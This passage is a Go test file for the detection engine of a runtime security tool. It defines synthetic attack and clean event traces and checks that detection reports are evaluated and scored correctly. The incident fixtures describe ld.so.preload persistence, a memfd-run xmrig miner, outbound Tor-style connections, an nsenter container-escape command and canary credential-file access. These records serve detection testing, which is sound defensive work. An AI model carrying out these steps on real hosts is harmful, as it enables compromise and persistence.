package detection

import (
	"fmt"
	"math"
	"net/netip"
	"net/url"
	"path"
	"path/filepath"
	"sort"
	"strings"
	"testing"
	"time"

	"github.com/lilfrogdev/vulnfrog/internal/ebpf"
	"github.com/lilfrogdev/vulnfrog/internal/models"
)

func holdoutTestCorpus() []HoldoutTrace {
	base := time.Date(2026, 4, 1, 12, 0, 0, 0, time.UTC)
	reconBase := time.Date(2026, 4, 1, 13, 0, 0, 0, time.UTC)
	adminBase := time.Date(2026, 4, 2, 9, 0, 0, 0, time.UTC)
	ciBase := time.Date(2026, 4, 2, 10, 0, 0, 0, time.UTC)
	pkgBase := time.Date(2026, 4, 3, 8, 0, 0, 0, time.UTC)

	var reconEvents []HoldoutEvent
	probes := []string{"whoami", "uname", "ip", "ifconfig", "ss", "netstat", "find", "printenv"}
	for i, probe := range probes {
		at := reconBase.Add(time.Duration(i) * 30 * time.Second)
		reconEvents = append(reconEvents, HoldoutEvent{
			ArrivalTime: at,
			Event: models.RuntimeEvent{
				ID:        fmt.Sprintf("ho-recon-%d", i),
				Timestamp: at,
				Kind:      models.RuntimeKindExec,
				Comm:      probe,
				Exe:       "/usr/bin/" + probe,
				PID:       uint32(4100 + i),
				PPID:      1,
				UID:       1000,
			},
		})
		for j := 0; j < 120; j++ {
			noiseAt := at.Add(time.Duration(j+1) * time.Millisecond)
			reconEvents = append(reconEvents, HoldoutEvent{
				ArrivalTime: noiseAt,
				Event: models.RuntimeEvent{
					ID:        fmt.Sprintf("ho-recon-noise-%d-%d", i, j),
					Timestamp: noiseAt,
					Kind:      models.RuntimeKindExec,
					Comm:      "id",
					Exe:       "/usr/bin/id",
					PID:       uint32(5100 + j),
					PPID:      1,
					UID:       1000,
				},
			})
		}
	}

	return []HoldoutTrace{
		{
			HoldoutTraceInput: HoldoutTraceInput{
				ID:     "ho-inc-helian-chain",
				HostID: "host-helian-k1",
				Events: []HoldoutEvent{
					{
						ArrivalTime: base,
						Event: models.RuntimeEvent{
							ID:        "ho-helian-1",
							Timestamp: base,
							Kind:      models.RuntimeKindExec,
							Comm:      "[kworker/u16:2]",
							Exe:       "/var/lib/.kworkerd/guard",
							PID:       9001,
							PPID:      1,
						},
					},
					{
						ArrivalTime: base.Add(time.Second),
						Event: models.RuntimeEvent{
							ID:        "ho-helian-2",
							Timestamp: base.Add(time.Second),
							Kind:      models.RuntimeKindFileOpen,
							Comm:      "sh",
							Exe:       "/bin/sh",
							FilePath:  "/etc/ld.so.preload",
							OpenFlags: ebpf.OpenFlagWrOnly | ebpf.OpenFlagCreat,
							PID:       9002,
							PPID:      1,
						},
					},
					{
						ArrivalTime: base.Add(2 * time.Second),
						Event: models.RuntimeEvent{
							ID:        "ho-helian-3",
							Timestamp: base.Add(2 * time.Second),
							Kind:      models.RuntimeKindExec,
							Comm:      "helper",
							Exe:       "/memfd:xmrig",
							PID:       9003,
							PPID:      1,
						},
					},
					{
						ArrivalTime: base.Add(3 * time.Second),
						Event: models.RuntimeEvent{
							ID:        "ho-helian-4",
							Timestamp: base.Add(3 * time.Second),
							Kind:      models.RuntimeKindNetConnect,
							Comm:      "redis-server",
							Exe:       "/memfd:xmrig",
							DestIP:    "185.220.101.47",
							DestPort:  9001,
							PID:       9004,
							PPID:      1,
						},
					},
				},
			},
			Name:                 "anonymized helian chain",
			Category:             "incident",
			ExpectedPrimaryRules: []string{ebpf.RuleProcessMasquerade, ebpf.RulePreloadPersistence, ebpf.RuleMemfdExec},
			ExpectedStages:       []string{ebpf.StageMasquerade, ebpf.StagePersistence, ebpf.StageFilelessExec, ebpf.StageOutboundC2},
			ExpectAttackChain:    true,
			MinChainStages:       4,
		},
		{
			HoldoutTraceInput: HoldoutTraceInput{
				ID:     "ho-inc-slow-recon",
				HostID: "host-recon-k1",
				Events: reconEvents,
			},
			Name:               "slow and low recon under saturation",
			Category:           "incident",
			ExpectedBurstRules: []string{ebpf.RuleAgenticReconBurst},
		},
		{
			HoldoutTraceInput: HoldoutTraceInput{
				ID:     "ho-inc-deleted-stratum",
				HostID: "host-miner-k1",
				Events: []HoldoutEvent{
					{
						ArrivalTime: base,
						Event: models.RuntimeEvent{
							ID:         "ho-miner-1",
							Timestamp:  base,
							Kind:       models.RuntimeKindNetConnect,
							Comm:       "worker",
							Exe:        "/opt/app/worker",
							ExeDeleted: true,
							DestIP:     "185.220.101.47",
							DestPort:   3333,
							PID:        6101,
							PPID:       1,
							UID:        1000,
						},
					},
				},
			},
			Name:                 "corroborated stratum mining from deleted binary",
			Category:             "incident",
			ExpectedPrimaryRules: []string{ebpf.RuleCryptoMiner},
		},
		{
			HoldoutTraceInput: HoldoutTraceInput{
				ID:     "ho-inc-tor-escape",
				HostID: "host-escape-k1",
				Events: []HoldoutEvent{
					{
						ArrivalTime: base,
						Event: models.RuntimeEvent{
							ID:          "ho-escape-1",
							Timestamp:   base,
							Kind:        models.RuntimeKindExec,
							Comm:        "nsenter",
							Exe:         "/usr/bin/nsenter",
							Args:        "nsenter -t 1 --mount --pid -- true",
							ContainerID: "ctr-4f2a9c",
							PID:         7101,
							PPID:        1,
							UID:         0,
						},
					},
					{
						ArrivalTime: base.Add(time.Second),
						Event: models.RuntimeEvent{
							ID:        "ho-escape-2",
							Timestamp: base.Add(time.Second),
							Kind:      models.RuntimeKindNetConnect,
							Comm:      "proxy",
							Exe:       "/var/lib/.ops/proxy",
							DestIP:    "185.220.101.47",
							DestPort:  9001,
							PID:       7102,
							PPID:      1,
							UID:       1000,
						},
					},
				},
			},
			Name:                 "corroborated tor c2 and container escape",
			Category:             "incident",
			ExpectedPrimaryRules: []string{ebpf.RuleContainerEscape, ebpf.RuleSuspiciousOutbound},
			ExpectedStages:       []string{ebpf.StageContainerEscape, ebpf.StageOutboundC2},
			ExpectAttackChain:    true,
			MinChainStages:       2,
		},
		{
			HoldoutTraceInput: HoldoutTraceInput{
				ID:          "ho-inc-auth-canary-tie",
				HostID:      "host-tie-k1",
				CanaryPaths: []string{"/var/lib/vulnfrog-canaries/.env.prod"},
				AuthBursts: []HoldoutAuthBurst{
					{Timestamp: base, SrcIP: "198.51.100.7", FailedCount: 12},
				},
				Events: []HoldoutEvent{
					{
						ArrivalTime: base,
						Event: models.RuntimeEvent{
							ID:        "ho-tie-1",
							Timestamp: base,
							Kind:      models.RuntimeKindFileOpen,
							Comm:      "sh",
							Exe:       "/bin/sh",
							FilePath:  "/var/lib/vulnfrog-canaries/.env.prod",
							PID:       8101,
							PPID:      1,
							UID:       1000,
						},
					},
				},
			},
			Name:                 "auth burst and canary access with exact tie",
			Category:             "incident",
			ExpectedPrimaryRules: []string{ebpf.RuleCanaryAccess},
			ExpectedStages:       []string{ebpf.StageAuthBurst, ebpf.StageCanaryAccess},
			ExpectAttackChain:    true,
			MinChainStages:       2,
		},
		{
			HoldoutTraceInput: HoldoutTraceInput{
				ID:     "ho-clean-admin-noise",
				HostID: "host-admin-k1",
				Events: []HoldoutEvent{
					{ArrivalTime: adminBase, Event: models.RuntimeEvent{ID: "ho-admin-1", Timestamp: adminBase, Kind: models.RuntimeKindExec, Comm: "kworker/u16:2", Exe: "/bin/busybox", Args: "busybox sh", PID: 101, UID: 0}},
					{ArrivalTime: adminBase.Add(time.Second), Event: models.RuntimeEvent{ID: "ho-admin-2", Timestamp: adminBase.Add(time.Second), Kind: models.RuntimeKindExec, Comm: "ls", Exe: "/bin/busybox", Args: "ls -l /var/log", PID: 102, UID: 0}},
					{ArrivalTime: adminBase.Add(2 * time.Second), Event: models.RuntimeEvent{ID: "ho-admin-3", Timestamp: adminBase.Add(2 * time.Second), Kind: models.RuntimeKindExec, Comm: "(sd-pam)", Exe: "/usr/lib/systemd/systemd", Args: "/usr/lib/systemd/systemd --user", PID: 201, UID: 1000}},
					{ArrivalTime: adminBase.Add(3 * time.Second), Event: models.RuntimeEvent{ID: "ho-admin-4", Timestamp: adminBase.Add(3 * time.Second), Kind: models.RuntimeKindExec, Comm: "sshd: root@pts/0", Exe: "/usr/sbin/sshd", Args: "sshd: root@pts/0", PID: 202, UID: 0}},
					{ArrivalTime: adminBase.Add(4 * time.Second), Event: models.RuntimeEvent{ID: "ho-admin-5", Timestamp: adminBase.Add(4 * time.Second), Kind: models.RuntimeKindExec, Comm: "nginx: worker", Exe: "/usr/sbin/nginx", Args: "nginx: worker process", PID: 301, UID: 33}},
					{ArrivalTime: adminBase.Add(5 * time.Second), Event: models.RuntimeEvent{ID: "ho-admin-6", Timestamp: adminBase.Add(5 * time.Second), Kind: models.RuntimeKindExec, Comm: "kworker", Exe: "/usr/bin/java", Args: "java -jar /opt/app/worker.jar", PID: 401, UID: 1000}},
					{ArrivalTime: adminBase.Add(6 * time.Second), Event: models.RuntimeEvent{ID: "ho-admin-7", Timestamp: adminBase.Add(6 * time.Second), Kind: models.RuntimeKindExec, Comm: "sshd", Exe: "/usr/sbin/sshd", ExeDeleted: true, PID: 501, UID: 0}},
					{ArrivalTime: adminBase.Add(7 * time.Second), Event: models.RuntimeEvent{ID: "ho-admin-8", Timestamp: adminBase.Add(7 * time.Second), Kind: models.RuntimeKindExec, Comm: "runc", Exe: "/memfd:runc_cloned:/proc/self/exe (deleted)", ExeDeleted: true, PID: 601, UID: 0}},
				},
			},
			Name:     "noisy admin and system workload",
			Category: "clean",
		},
		{
			HoldoutTraceInput: HoldoutTraceInput{
				ID:     "ho-clean-cidev-network",
				HostID: "host-cidev-k1",
				Events: []HoldoutEvent{
					{ArrivalTime: ciBase, Event: models.RuntimeEvent{ID: "ho-ci-1", Timestamp: ciBase, Kind: models.RuntimeKindExec, Comm: "java", Exe: "/opt/selenium/java", Args: "-jar /opt/selenium/selenium-server.jar --port 4444", PID: 1101, UID: 1000}},
					{ArrivalTime: ciBase.Add(time.Second), Event: models.RuntimeEvent{ID: "ho-ci-2", Timestamp: ciBase.Add(time.Second), Kind: models.RuntimeKindNetConnect, Comm: "java", Exe: "/opt/selenium/java", DestIP: "185.220.101.47", DestPort: 4444, PID: 1101, UID: 1000}},
					{ArrivalTime: ciBase.Add(2 * time.Second), Event: models.RuntimeEvent{ID: "ho-ci-3", Timestamp: ciBase.Add(2 * time.Second), Kind: models.RuntimeKindNetConnect, Comm: "node", Exe: "/usr/bin/node", DestIP: "185.220.101.47", DestPort: 3333, PID: 1102, UID: 1000}},
					{ArrivalTime: ciBase.Add(3 * time.Second), Event: models.RuntimeEvent{ID: "ho-ci-4", Timestamp: ciBase.Add(3 * time.Second), Kind: models.RuntimeKindNetConnect, Comm: "go", Exe: "/usr/bin/go", DestIP: "185.220.101.47", DestPort: 5555, PID: 1103, UID: 1000}},
					{ArrivalTime: ciBase.Add(4 * time.Second), Event: models.RuntimeEvent{ID: "ho-ci-5", Timestamp: ciBase.Add(4 * time.Second), Kind: models.RuntimeKindNetConnect, Comm: "tor", Exe: "/usr/bin/tor", DestIP: "185.220.101.47", DestPort: 9001, PID: 1104, UID: 100}},
					{ArrivalTime: ciBase.Add(5 * time.Second), Event: models.RuntimeEvent{ID: "ho-ci-6", Timestamp: ciBase.Add(5 * time.Second), Kind: models.RuntimeKindNetConnect, Comm: "tor", Exe: "/usr/sbin/tor", DestIP: "185.220.101.47", DestPort: 9030, PID: 1105, UID: 100}},
					{ArrivalTime: ciBase.Add(6 * time.Second), Event: models.RuntimeEvent{ID: "ho-ci-7", Timestamp: ciBase.Add(6 * time.Second), Kind: models.RuntimeKindExec, Comm: "node", Exe: "/home/dev/.nvm/versions/node/v20.11.0/bin/node", Args: "--version", PID: 1106, UID: 1000}},
					{ArrivalTime: ciBase.Add(7 * time.Second), Event: models.RuntimeEvent{ID: "ho-ci-8", Timestamp: ciBase.Add(7 * time.Second), Kind: models.RuntimeKindNetConnect, Comm: "node", Exe: "/home/dev/.nvm/versions/node/v20.11.0/bin/node", DestIP: "185.220.101.47", DestPort: 3333, PID: 1106, UID: 1000}},
					{ArrivalTime: ciBase.Add(8 * time.Second), Event: models.RuntimeEvent{ID: "ho-ci-9", Timestamp: ciBase.Add(8 * time.Second), Kind: models.RuntimeKindExec, Comm: "cargo", Exe: "/home/dev/.cargo/bin/cargo", Args: "build", PID: 1107, UID: 1000}},
					{ArrivalTime: ciBase.Add(9 * time.Second), Event: models.RuntimeEvent{ID: "ho-ci-10", Timestamp: ciBase.Add(9 * time.Second), Kind: models.RuntimeKindNetConnect, Comm: "tool", Exe: "/home/dev/.cargo/bin/tool", DestIP: "185.220.101.47", DestPort: 5555, PID: 1108, UID: 1000}},
				},
			},
			Name:     "clean ci dev and network workload",
			Category: "clean",
		},
		{
			HoldoutTraceInput: HoldoutTraceInput{
				ID:     "ho-clean-package-ldso",
				HostID: "host-pkg-k1",
				Events: []HoldoutEvent{
					{ArrivalTime: pkgBase, Event: models.RuntimeEvent{ID: "ho-pkg-1", Timestamp: pkgBase, Kind: models.RuntimeKindFileOpen, Comm: "dpkg", Exe: "/usr/bin/dpkg", FilePath: "/etc/ld.so.preload", OpenFlags: ebpf.OpenFlagWrOnly | ebpf.OpenFlagCreat, PID: 1201, UID: 0}},
					{ArrivalTime: pkgBase.Add(time.Second), Event: models.RuntimeEvent{ID: "ho-pkg-2", Timestamp: pkgBase.Add(time.Second), Kind: models.RuntimeKindFileOpen, Comm: "apt", Exe: "/usr/bin/apt", FilePath: "/etc/cron.d/pkg-upgrade", OpenFlags: ebpf.OpenFlagWrOnly | ebpf.OpenFlagCreat, PID: 1202, UID: 0}},
					{ArrivalTime: pkgBase.Add(2 * time.Second), Event: models.RuntimeEvent{ID: "ho-pkg-3", Timestamp: pkgBase.Add(2 * time.Second), Kind: models.RuntimeKindFileOpen, Comm: "systemd", Exe: "/lib/systemd/systemd", FilePath: "/etc/systemd/system/demo.service", OpenFlags: ebpf.OpenFlagWrOnly | ebpf.OpenFlagTrunc, PID: 1203, UID: 0}},
					{ArrivalTime: pkgBase.Add(3 * time.Second), Event: models.RuntimeEvent{ID: "ho-pkg-4", Timestamp: pkgBase.Add(3 * time.Second), Kind: models.RuntimeKindFileOpen, Comm: "ld.so", Exe: "/lib64/ld-linux-x86-64.so.2", FilePath: "/etc/ld.so.preload", OpenFlags: 0, PID: 1204, UID: 0}},
					{ArrivalTime: pkgBase.Add(4 * time.Second), Event: models.RuntimeEvent{ID: "ho-pkg-5", Timestamp: pkgBase.Add(4 * time.Second), Kind: models.RuntimeKindFileOpen, Comm: "sh", Exe: "/bin/sh", FilePath: "/etc/ld.so.preload", OpenFlags: ebpf.OpenFlagPath | ebpf.OpenFlagWrOnly, PID: 1205, UID: 0}},
					{ArrivalTime: pkgBase.Add(10 * time.Minute), Event: models.RuntimeEvent{ID: "ho-pkg-dup", Timestamp: pkgBase.Add(-10 * time.Minute), Kind: models.RuntimeKindFileOpen, Comm: "dpkg", Exe: "/usr/bin/dpkg", FilePath: "/etc/ld.so.preload", OpenFlags: ebpf.OpenFlagWrOnly | ebpf.OpenFlagCreat, PID: 1206, UID: 0}},
					{ArrivalTime: pkgBase.Add(11 * time.Minute), Event: models.RuntimeEvent{ID: "ho-pkg-dup", Timestamp: pkgBase.Add(-10 * time.Minute), Kind: models.RuntimeKindFileOpen, Comm: "dpkg", Exe: "/usr/bin/dpkg", FilePath: "/etc/ld.so.preload", OpenFlags: ebpf.OpenFlagWrOnly | ebpf.OpenFlagCreat, PID: 1206, UID: 0}},
				},
			},
			Name:     "clean package management and ldso workload",
			Category: "clean",
		},
	}
}

func TestHoldoutJustBetterCorpusV022BeatsV021(t *testing.T) {
	corpus := holdoutTestCorpus()
	baseline := EvaluateHoldoutCorpusWith(HoldoutCorpusVersion, corpus, runV021HoldoutTrace)
	candidate := EvaluateHoldoutCorpus(HoldoutCorpusVersion, corpus)

	if candidate.CorpusVersion != HoldoutCorpusVersion {
		t.Fatalf("candidate corpus version = %q", candidate.CorpusVersion)
	}
	if candidate.CorpusDigest == "" || candidate.CorpusDigest != baseline.CorpusDigest {
		t.Fatalf("digest mismatch: candidate=%q baseline=%q", candidate.CorpusDigest, baseline.CorpusDigest)
	}
	if candidate.TotalTraces != len(corpus) || candidate.IncidentTraces == 0 || candidate.CleanTraces == 0 {
		t.Fatalf("unexpected trace counts: %+v", candidate)
	}
	if candidate.Recall != 1.0 {
		t.Fatalf("candidate recall = %v, want 1.0; results=%+v", candidate.Recall, candidate.Results)
	}
	if candidate.FalsePositiveCount != 0 || candidate.FalsePositiveRate != 0 {
		t.Fatalf("candidate false positives count=%d rate=%v", candidate.FalsePositiveCount, candidate.FalsePositiveRate)
	}
	for _, result := range candidate.Results {
		if !result.Passed {
			t.Errorf("candidate trace %s failed: %+v", result.ID, result)
		}
	}
	if baseline.Recall >= candidate.Recall {
		t.Fatalf("baseline recall %v did not trail candidate %v", baseline.Recall, candidate.Recall)
	}
	ok, reason := CompareHoldoutReports(baseline, candidate)
	if !ok {
		t.Fatalf("CompareHoldoutReports(v021, v022) = false: %s", reason)
	}
	if reverse, _ := CompareHoldoutReports(candidate, baseline); reverse {
		t.Fatal("CompareHoldoutReports(v022, v021) unexpectedly true")
	}
}

func TestHoldoutCompareRejectsIncompleteOrRegressingReports(t *testing.T) {
	base := time.Date(2026, 4, 4, 0, 0, 0, 0, time.UTC)
	traces := []HoldoutTrace{
		{
			HoldoutTraceInput: HoldoutTraceInput{
				ID:     "cmp-inc-1",
				HostID: "host-cmp-inc",
				Events: []HoldoutEvent{{ArrivalTime: base, Event: models.RuntimeEvent{ID: "cmp-1", Timestamp: base, Kind: models.RuntimeKindExec, Comm: "helper", Exe: "/memfd:cmp"}}},
			},
			Name:                 "cmp incident",
			Category:             "incident",
			ExpectedPrimaryRules: []string{ebpf.RuleMemfdExec},
		},
		{
			HoldoutTraceInput: HoldoutTraceInput{
				ID:     "cmp-clean-1",
				HostID: "host-cmp-clean",
				Events: []HoldoutEvent{{ArrivalTime: base, Event: models.RuntimeEvent{ID: "cmp-2", Timestamp: base, Kind: models.RuntimeKindExec, Comm: "true", Exe: "/usr/bin/true"}}},
			},
			Name:     "cmp clean",
			Category: "clean",
		},
	}
	baseline := EvaluateHoldoutCorpusWith(HoldoutCorpusVersion, traces, func(HoldoutTraceInput) HoldoutObserved {
		return HoldoutObserved{}
	})
	candidate := EvaluateHoldoutCorpus(HoldoutCorpusVersion, traces)
	ok, reason := CompareHoldoutReports(baseline, candidate)
	if !ok {
		t.Fatalf("valid improvement rejected: %s", reason)
	}

	cases := []struct {
		name   string
		mutate func(HoldoutEvalReport) HoldoutEvalReport
	}{
		{"equal recall", func(r HoldoutEvalReport) HoldoutEvalReport {
			r.Recall = baseline.Recall
			return r
		}},
		{"false positive increase", func(r HoldoutEvalReport) HoldoutEvalReport {
			r.FalsePositiveCount = baseline.FalsePositiveCount + 1
			return r
		}},
		{"version mismatch", func(r HoldoutEvalReport) HoldoutEvalReport {
			r.CorpusVersion = "v0.22.0-holdout-2"
			return r
		}},
		{"missing version", func(r HoldoutEvalReport) HoldoutEvalReport {
			r.CorpusVersion = ""
			return r
		}},
		{"digest mismatch", func(r HoldoutEvalReport) HoldoutEvalReport {
			r.CorpusDigest = strings.Repeat("0", 64)
			return r
		}},
		{"missing digest", func(r HoldoutEvalReport) HoldoutEvalReport {
			r.CorpusDigest = ""
			return r
		}},
		{"empty clean", func(r HoldoutEvalReport) HoldoutEvalReport {
			r.CleanTraces = 0
			r.CleanPassed = 0
			r.Results = []HoldoutTraceResult{r.Results[0]}
			r.TotalTraces = 1
			return r
		}},
		{"empty incident", func(r HoldoutEvalReport) HoldoutEvalReport {
			r.IncidentTraces = 0
			r.IncidentPassed = 0
			r.Results = []HoldoutTraceResult{r.Results[1]}
			r.TotalTraces = 1
			return r
		}},
		{"total mismatch", func(r HoldoutEvalReport) HoldoutEvalReport {
			r.TotalTraces++
			return r
		}},
		{"incomplete results", func(r HoldoutEvalReport) HoldoutEvalReport {
			r.Results = r.Results[:len(r.Results)-1]
			return r
		}},
		{"trace id mismatch", func(r HoldoutEvalReport) HoldoutEvalReport {
			r.Results = append([]HoldoutTraceResult(nil), r.Results...)
			r.Results[0].ID = "different-id"
			return r
		}},
		{"category mismatch", func(r HoldoutEvalReport) HoldoutEvalReport {
			r.Results = append([]HoldoutTraceResult(nil), r.Results...)
			r.Results[0].Category = "clean"
			return r
		}},
		{"nan recall", func(r HoldoutEvalReport) HoldoutEvalReport {
			r.Recall = math.NaN()
			return r
		}},
		{"infinite false positive rate", func(r HoldoutEvalReport) HoldoutEvalReport {
			r.FalsePositiveRate = math.Inf(1)
			return r
		}},
		{"tampered recall", func(r HoldoutEvalReport) HoldoutEvalReport {
			r.Recall = 0.5
			return r
		}},
		{"negative false positive count", func(r HoldoutEvalReport) HoldoutEvalReport {
			r.FalsePositiveCount = -1
			return r
		}},
		{"blank trace id", func(r HoldoutEvalReport) HoldoutEvalReport {
			r.Results = append([]HoldoutTraceResult(nil), r.Results...)
			r.Results[0].ID = ""
			return r
		}},
		{"duplicate trace id", func(r HoldoutEvalReport) HoldoutEvalReport {
			r.Results = append([]HoldoutTraceResult(nil), r.Results...)
			r.Results[1].ID = r.Results[0].ID
			return r
		}},
	}
	for _, tc := range cases {
		t.Run(tc.name, func(t *testing.T) {
			ok, reason := CompareHoldoutReports(baseline, tc.mutate(candidate))
			if ok {
				t.Fatalf("expected rejection for %s", tc.name)
			}
			if reason == "" {
				t.Fatal("expected rejection reason")
			}
		})
	}
	if ok, _ := CompareHoldoutReports(candidate, baseline); ok {
		t.Fatal("candidate cannot be baseline of lower recall")
	}
	badBaseline := baseline
	badBaseline.Recall = math.NaN()
	if ok, _ := CompareHoldoutReports(badBaseline, candidate); ok {
		t.Fatal("baseline with NaN recall accepted")
	}
	badBaseline = baseline
	badBaseline.Recall = 0.9
	if ok, _ := CompareHoldoutReports(badBaseline, candidate); ok {
		t.Fatal("baseline with tampered recall accepted")
	}
}

func TestHoldoutCloneBlindInputScrubsAndIsolates(t *testing.T) {
	base := time.Date(2026, 4, 5, 0, 0, 0, 0, time.UTC)
	original := HoldoutTraceInput{
		ID:          "iso-trace",
		HostID:      "host-iso",
		Allowlist:   []string{"/opt/allowed"},
		CanaryPaths: []string{"/var/lib/vulnfrog-canaries/kubeconfig"},
		AuthBursts: []HoldoutAuthBurst{
			{Timestamp: base, SrcIP: "198.51.100.9", FailedCount: 3},
		},
		Events: []HoldoutEvent{
			{
				ArrivalTime: base,
				Event: models.RuntimeEvent{
					ID:             "iso-1",
					Timestamp:      base,
					Kind:           models.RuntimeKindExec,
					Comm:           "worker",
					Exe:            "/tmp/worker",
					RuleID:         ebpf.RuleMemfdExec,
					RuleTitle:      "pre-tagged title",
					MITRETechnique: "T1620",
					Severity:       models.SeverityCritical,
				},
			},
		},
	}
	trace := HoldoutTrace{HoldoutTraceInput: original, Name: "isolation", Category: "incident"}

	var capturedEvent models.RuntimeEvent
	var capturedAllowlist, capturedCanaries []string
	var capturedSrcIP string
	runs := 0
	runner := func(in HoldoutTraceInput) HoldoutObserved {
		runs++
		capturedEvent = in.Events[0].Event
		capturedAllowlist = append([]string(nil), in.Allowlist...)
		capturedCanaries = append([]string(nil), in.CanaryPaths...)
		capturedSrcIP = in.AuthBursts[0].SrcIP
		in.Allowlist[0] = "mutated-allowlist"
		in.CanaryPaths[0] = "/mutated-canary"
		in.AuthBursts[0].SrcIP = "mutated-ip"
		in.Events[0].Event.RuleID = "injected-rule"
		in.Events[0].Event.RuleTitle = "injected-title"
		in.Events[0].Event.MITRETechnique = "T0000"
		in.Events[0].Event.Severity = models.SeverityCritical
		in.Events[0].Event.Comm = "mutated-comm"
		return HoldoutObserved{}
	}

	EvaluateHoldoutCorpusWith("iso-version", []HoldoutTrace{trace}, runner)
	EvaluateHoldoutCorpusWith("iso-version", []HoldoutTrace{trace}, runner)
	if runs != 2 {
		t.Fatalf("runner invocations = %d, want 2", runs)
	}
	if capturedEvent.RuleID != "" || capturedEvent.RuleTitle != "" || capturedEvent.MITRETechnique != "" {
		t.Fatalf("pre-tagged detection fields leaked: %+v", capturedEvent)
	}
	if capturedEvent.Severity != models.SeverityInfo {
		t.Fatalf("pre-tagged severity leaked: %q", capturedEvent.Severity)
	}
	if capturedEvent.Comm != "worker" {
		t.Fatalf("runner saw mutated comm from prior call: %q", capturedEvent.Comm)
	}
	if len(capturedAllowlist) != 1 || capturedAllowlist[0] != "/opt/allowed" {
		t.Fatalf("allowlist = %v", capturedAllowlist)
	}
	if len(capturedCanaries) != 1 || capturedCanaries[0] != "/var/lib/vulnfrog-canaries/kubeconfig" {
		t.Fatalf("canary paths = %v", capturedCanaries)
	}
	if capturedSrcIP != "198.51.100.9" {
		t.Fatalf("auth burst src ip = %q", capturedSrcIP)
	}
	if original.Allowlist[0] != "/opt/allowed" || original.CanaryPaths[0] != "/var/lib/vulnfrog-canaries/kubeconfig" || original.AuthBursts[0].SrcIP != "198.51.100.9" {
		t.Fatalf("runner mutated original corpus input: %+v", original)
	}
	ev := original.Events[0].Event
	if ev.RuleID != ebpf.RuleMemfdExec || ev.RuleTitle != "pre-tagged title" || ev.MITRETechnique != "T1620" || ev.Severity != models.SeverityCritical || ev.Comm != "worker" {
		t.Fatalf("original event changed: %+v", ev)
	}
}

func TestHoldoutReplayDedupByWorkspaceHostEventID(t *testing.T) {
	base := time.Date(2026, 4, 6, 0, 0, 0, 0, time.UTC)
	evt := models.RuntimeEvent{
		ID:        "rte_dup_1",
		Timestamp: base,
		Kind:      models.RuntimeKindExec,
		Comm:      "helper",
		Exe:       "/memfd:dup",
	}
	input := HoldoutTraceInput{
		ID:     "dup-trace",
		HostID: "host-dup",
		Events: []HoldoutEvent{
			{ArrivalTime: base, Event: evt},
			{ArrivalTime: base.Add(time.Second), Event: evt},
		},
	}
	obs := RunCurrentHoldoutTrace(input)
	if len(obs.PrimaryAlerts) != 1 {
		t.Fatalf("duplicate event IDs produced %d primary alerts, want 1", len(obs.PrimaryAlerts))
	}
	if len(obs.PrimaryAlerts) == 1 && obs.PrimaryAlerts[0].RuleID != ebpf.RuleMemfdExec {
		t.Fatalf("primary alert rule = %q", obs.PrimaryAlerts[0].RuleID)
	}

	second := evt
	second.ID = "rte_dup_2"
	second.Timestamp = base.Add(2 * time.Second)
	input.Events[1] = HoldoutEvent{ArrivalTime: base.Add(2 * time.Second), Event: second}
	obs = RunCurrentHoldoutTrace(input)
	if len(obs.PrimaryAlerts) != 2 {
		t.Fatalf("distinct event IDs produced %d primary alerts, want 2", len(obs.PrimaryAlerts))
	}
}

func TestHoldoutAuthBurstTieProcessedBeforeEvent(t *testing.T) {
	base := time.Date(2026, 4, 7, 0, 0, 0, 0, time.UTC)
	input := HoldoutTraceInput{
		ID:          "tie-order",
		HostID:      "host-tie-order",
		CanaryPaths: []string{"/var/lib/vulnfrog-canaries/kubeconfig"},
		AuthBursts: []HoldoutAuthBurst{
			{Timestamp: base, SrcIP: "198.51.100.20", FailedCount: 9},
		},
		Events: []HoldoutEvent{
			{
				ArrivalTime: base,
				Event: models.RuntimeEvent{
					ID:        "tie-order-1",
					Timestamp: base,
					Kind:      models.RuntimeKindFileOpen,
					Comm:      "sh",
					Exe:       "/bin/sh",
					FilePath:  "/var/lib/vulnfrog-canaries/kubeconfig",
					PID:       9201,
					UID:       1000,
				},
			},
		},
	}
	obs := RunCurrentHoldoutTrace(input)
	if len(obs.ChainAlerts) != 1 {
		t.Fatalf("chain alerts = %d, want 1", len(obs.ChainAlerts))
	}
	if obs.ChainAlerts[0].Event.Kind != models.RuntimeKindFileOpen {
		t.Fatalf("chain alert triggered by %q, want auth burst processed before event", obs.ChainAlerts[0].Event.Kind)
	}
	stages := holdoutEvidenceStages(obs.ChainAlerts[0].Evidence)
	if len(stages) != 2 || stages[0] != ebpf.StageAuthBurst || stages[1] != ebpf.StageCanaryAccess {
		t.Fatalf("chain stages = %v, want auth_burst and canary_access", stages)
	}
}

func TestHoldoutScoreCleanFalsePositivesAndForbiddenRules(t *testing.T) {
	base := time.Date(2026, 4, 8, 0, 0, 0, 0, time.UTC)
	clean := HoldoutTrace{HoldoutTraceInput: HoldoutTraceInput{ID: "score-clean"}, Category: "clean"}
	obs := HoldoutObserved{
		PrimaryAlerts: []models.RuntimeEvent{
			{RuleID: ebpf.RuleMemfdExec, Timestamp: base},
			{RuleID: ebpf.RuleMemfdExec, Timestamp: base},
		},
		BurstAlerts: []ebpf.BehavioralAlert{{Match: ebpf.DetectionMatch{RuleID: ebpf.RuleAgenticReconBurst}}},
	}
	result := ScoreHoldoutTrace(clean, obs)
	if result.Passed {
		t.Fatal("clean trace with alerts passed")
	}
	if result.FalsePositiveCount != 3 {
		t.Fatalf("clean false positive count = %d, want 3", result.FalsePositiveCount)
	}
	if len(result.FalsePositives) != 2 {
		t.Fatalf("clean false positive rules = %v", result.FalsePositives)
	}
	report := EvaluateHoldoutCorpusWith("v", []HoldoutTrace{
		clean,
		{
			HoldoutTraceInput:    HoldoutTraceInput{ID: "score-inc", HostID: "host-score-inc"},
			Name:                 "score incident",
			Category:             "incident",
			ExpectedPrimaryRules: []string{ebpf.RuleMemfdExec},
			ForbiddenRules:       []string{ebpf.RuleCryptoMiner},
		},
	}, func(in HoldoutTraceInput) HoldoutObserved {
		if in.ID == "score-clean" {
			return obs
		}
		return HoldoutObserved{PrimaryAlerts: []models.RuntimeEvent{
			{RuleID: ebpf.RuleMemfdExec},
			{RuleID: ebpf.RuleCryptoMiner},
		}}
	})
	if report.FalsePositiveCount != 4 {
		t.Fatalf("false positive count = %d, want 4", report.FalsePositiveCount)
	}
	if report.Results[1].Passed {
		t.Fatal("incident trace with forbidden rule fired passed")
	}
	if len(report.Results[1].FalsePositives) != 1 || report.Results[1].FalsePositives[0] != ebpf.RuleCryptoMiner {
		t.Fatalf("incident false positives = %v", report.Results[1].FalsePositives)
